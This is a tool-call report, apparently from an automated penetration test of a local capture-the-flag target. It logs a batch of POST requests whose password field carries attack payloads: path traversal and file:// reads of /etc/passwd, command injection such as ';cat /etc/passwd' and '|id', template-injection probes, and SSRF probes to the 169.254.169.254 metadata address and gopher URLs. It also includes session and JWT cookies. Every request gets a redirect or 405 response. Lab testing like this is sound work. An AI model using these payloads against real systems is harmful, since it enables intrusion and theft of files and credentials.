# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-8
- **Identifier**: lfi_cmd_ssrf_probe
- **Call ID**: 3ELT8SfBCpADTzOswniWEKiCM4I

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32791
body: |-
    username=test&user_id=10032&password=../../etc/passwd
    username=test&user_id=10032&password=....//....//etc/passwd
    username=test&user_id=10032&password=/etc/passwd
    username=test&user_id=10032&password=;cat /etc/passwd
    username=test&user_id=10032&password=|id
    username=test&user_id=10032&password=`id`
    username=test&user_id=10032&password=${7*7}
    username=test&user_id=10032&password={{7*7}}
    username=test&user_id=10032&password=http://127.0.0.1:32791/
    username=test&user_id=10032&password=http://169.254.169.254/latest/meta-data/
    username=test&user_id=10032&password=file:///etc/passwd
    username=test&user_id=10032&password=gopher://127.0.0.1:32791/_GET%20/%20HTTP/1.1
concurrent: 5
delay-seconds: 0
headers: |-
    Cookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahf2yA.EZlmhpFJjws8Ub9CZlaF9sbmxIs
    Content-Type: application/x-www-form-urlencoded
https: auto
keyword: flag
max-body-size: 4096
method: POST
paths: |-
    /password/test
    /password/test
    /password/test
    /password/test
    /password/test
    /password/test
    /password/test
    /password/test
    /dashboard
    /dashboard
    /dashboard
    /dashboard
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 12
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/12] /password/test -> Status: 302, Size: 239 bytes
[info] [2/12] /password/test -> Status: 302, Size: 239 bytes
[info] [6/12] /password/test -> Status: 302, Size: 239 bytes
[info] [4/12] /password/test -> Status: 302, Size: 239 bytes
[info] [3/12] /password/test -> Status: 302, Size: 239 bytes
[info] [8/12] /password/test -> Status: 302, Size: 239 bytes
[info] [9/12] /dashboard -> Status: 405, Size: 153 bytes
[info] [5/12] /password/test -> Status: 302, Size: 239 bytes
[info] [7/12] /password/test -> Status: 302, Size: 239 bytes
[info] [10/12] /dashboard -> Status: 405, Size: 153 bytes
[info] [11/12] /dashboard -> Status: 405, Size: 153 bytes
[info] [12/12] /dashboard -> Status: 405, Size: 153 bytes
[info] === Batch Request Summary ===
[info] Total: 12, Success: 12, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3222713338.txt
[info] === Batch HTTP Request Results ===
Total Requests: 12
Successful: 12
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /password/test
Status: 302
Size: 239 bytes
HTTPS: false
Response:
HTTP/1.1 302 FOUND
Date: Thu, 28 May 2026 08:24:50 GMT
Server: Apache/2.4.67 (Debian)
Location: /?error=Incorrect+password
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 239

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/?error=Incorrect+password">/?error=Incorrect+password</a>. If not, click the link.


--- Request #2 ---
Path: /password/test
Status: 302
Size: 239 bytes
HTTPS: false
Response:
HTTP/1.1 302 FOUND
Date: Thu, 28 May 2026 08:24:50 GMT
Server: Apache/2.4.67 (Debian)
Location: /?error=Incorrect+password
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 239

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/?error=Incorrect+password">/?error=Incorrect+password</a>. If not, click the link.


--- Request #6 ---
Path: /password/test
Status: 302
Size: 239 bytes
HTTPS: false
Response:
HTTP/1.1 302 FOUND
Date: Thu, 28 May 2026 08:24:50 GMT
Server: Apache/2.4.67 (Debian)
Location: /?error=Incorrect+password
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 239

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/?error=Incorrect+password">/?error=Incorrect+password</a>. If not, click the link.


--- Request #4 ---
Path: /password/test
Status: 302
Size: 239 bytes
HTTPS: false
Response:
HTTP/1.1 302 FOUND
Date: Thu, 28 May 2026 08:24:50 GMT
Server: Apache/2.4.67 (Debian)
Location: /?error=Incorrect+password
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 239

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/?error=Incorrect+password">/?error=Incorrect+password</a>. If not, click the link.


--- Request #3 ---
Path: /password/test
Status: 302
Size: 239 bytes
HTTPS: false
Response:
HTTP/1.1 302 FOUND
Date: Thu, 28 May 2026 08:24:50 GMT
Server: Apache/2.4.67 (Debian)
Location: /?error=Incorrect+password
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 239

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/?error=Incorrect+password">/?error=Incorrect+password</a>. If not, click the link.


--- Request #8 ---
Path: /password/test
Status: 302
Size: 239 bytes
HTTPS: false
Response:
HTTP/1.1 302 FOUND
Date: Thu, 28 May 2026 08:24:50 GMT
Server: Apache/2.4.67 (Debian)
Location: /?error=Incorrect+password
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 239

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/?error=Incorrect+password">/?error=Incorrect+password</a>. If not, click the link.


--- Request #9 ---
Path: /dashboard
Status: 405
Size: 153 bytes
HTTPS: false
Response:
HTTP/1.1 405 METHOD NOT ALLOWED
Date: Thu, 28 May 2026 08:24:50 GMT
Server: Apache/2.4.67 (Debian)
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 153

<!doctype html>
<html lang=en>
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>


--- Request #5 ---
Path: /password/test
Status: 302
Size: 239 bytes
HTTPS: false
Response:
HTTP/1.1 302 FOUND
Date: Thu, 28 May 2026 08:24:50 GMT
Server: Apache/2.4.67 (Debian)
Location: /?error=Incorrect+password
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 239

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/?error=Incorrect+password">/?error=Incorrect+password</a>. If not, click the link.


--- Request #7 ---
Path: /password/test
Status: 302
Size: 239 bytes
HTTPS: false
Response:
HTTP/1.1 302 FOUND
Date: Thu, 28 May 2026 08:24:50 GMT
Server: Apache/2.4.67 (Debian)
Location: /?error=Incorrect+password
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 239

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/?error=Incorrect+password">/?error=Incorrect+password</a>. If not, click the link.


--- Request #10 ---
Path: /dashboard
Status: 405
Size: 153 bytes
HTTPS: false
Response:
HTTP/1.1 405 METHOD NOT ALLOWED
Date: Thu, 28 May 2026 08:24:50 GMT
Server: Apache/2.4.67 (Debian)
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 153

<!doctype html>
<html lang=en>
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>


--- Request #11 ---
Path: /dashboard
Status: 405
Size: 153 bytes
HTTPS: false
Response:
HTTP/1.1 405 METHOD NOT ALLOWED
Date: Thu, 28 May 2026 08:24:50 GMT
Server: Apache/2.4.67 (Debian)
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 153

<!doctype html>
<html lang=en>
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>


--- Request #12 ---
Path: /dashboard
Status: 405
Size: 153 bytes
HTTPS: false
Response:
HTTP/1.1 405 METHOD NOT ALLOWED
Date: Thu, 28 May 2026 08:24:50 GMT
Server: Apache/2.4.67 (Debian)
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 153

<!doctype html>
<html lang=en>
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /password/test                                     302      239       
[info] 2      /password/test                                     302      239       
[info] 6      /password/test                                     302      239       
[info] 4      /password/test                                     302      239       
[info] 3      /password/test                                     302      239       
[info] 8      /password/test                                     302      239       
[info] 9      /dashboard                                         405      153       
[info] 5      /password/test                                     302      239       
[info] 7      /password/test                                     302      239       
[info] 10     /dashboard                                         405      153       
[info] 11     /dashboard                                         405      153       
[info] 12     /dashboard                                         405      153       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
